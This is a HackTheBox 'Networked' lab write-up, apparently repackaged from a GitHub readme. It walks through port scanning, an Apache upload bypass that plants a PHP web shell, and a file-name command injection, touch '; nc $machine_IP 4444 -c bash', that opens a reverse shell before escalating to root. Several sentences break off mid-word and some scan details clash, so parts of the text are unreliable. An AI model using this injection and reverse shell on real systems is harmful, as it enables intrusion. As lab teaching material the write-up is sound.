# Networked - Linux (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A35A8AE8F86E428C`
> Repository: darth-web/HackTheBox
> Original path: Networked/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Networked/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Networked had a relatively challenging user foothold aspect, requiring me to abuse an Apache misconfiguration allowing for file upload bypassing. After getting the first reverse shell as www-data, I exploited command injection in a script and then used an ifcg script to fully escalate my privileges as root.

## Concept

Networked had a relatively challenging user foothold aspect, requiring me to abuse an Apache misconfiguration allowing for file upload bypassing. After getting the first reverse shell as www-data, I exploited command injection in a script and then used an ifcg script to fully escalate my privileges as root.

## Objective

Reproduce the documented solution for Networked - Linux (Easy) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Port 80 - HTTP
- Source Code Review
- Privilege Escalation

## Tools

gobuster, netcat, file, docker

## Phases

### enumeration: Enumeration

I started Enumeration by running Rustscan on the the target.

**Expected:** rustscan -a $machine_IP -- -A -sV -sC -T4 -vv

-sC - Script Scan
-sV - Version Scan
-T4 - Timing Template
-A  - Aggresive Scan Options
-vv - Verbosity level

rustscan -a $machine_IP -- -A -sV -sC -T5 -v
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
🌍HACK THE PLANET🌍

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open $machine_IP:22
Open $machine_IP:8

### analysis: Port 80 - HTTP

The HTTP Landing Page indicates a regular message but running Gobuster on the target reveals the presence of a backup and uploads directory

```bash
tar -xvf backup.tar

index.php
lib.php
photos.php
upload.php
```

### exploitation: Source Code Review

upload.php ensures that appropriate steps are being followed to ensure that an uploaded file is saved properly. There is a required condition that the check_file_type($_FILES["myFile"]) is set to True and the file size is less than 60 KiB. A MIME type typically comes from checking the MIME database for file signatures. So something that starts with MZ is a Windows exe (or DLL). Linux executables start with \x7fELF. Wikipedia has a great page detailing this. So, as long as I send a small file tha

Documented artifact:
http://machine_IP/uploads/machine_IP.php.jpeg?cmd=id

**Expected:** shows the uploaded file and this can be potentially exploited to get a reverse shell.

### privilege_escalation: Privilege Escalation

I initially get a basic shell as the www-data user. crontab.guly shows a configuration file that runs php /home/guly/check_attack.php every 3 minutes where check_attack.php is a script that processes files in upload However, I am able to skip modifying the source code to get a reverse connection by creating a new file that follows the ; separator Once this was inserted, I only had to wait for a couple of minutes before picking up the netcat reverse shell I was able to grab the user.txt flag and

**Expected:** touch '; nc $machine_IP 4444 -c bash'
...
[guly@networked ~]$ sudo /usr/local/sbin/changename.sh
interface NAME:
test bash
interface PROXY_METHOD:
test

interface BROWSER_ONLY:
test
interface BOOTPROTO:
test
[root@networked network-scripts]# whoami
root
[root@networked network-scripts]# id
uid=0(root) gid=0(root) groups=0(root)

## Source

- Repository: `darth-web/HackTheBox`
- Path: `Networked/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Networked/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
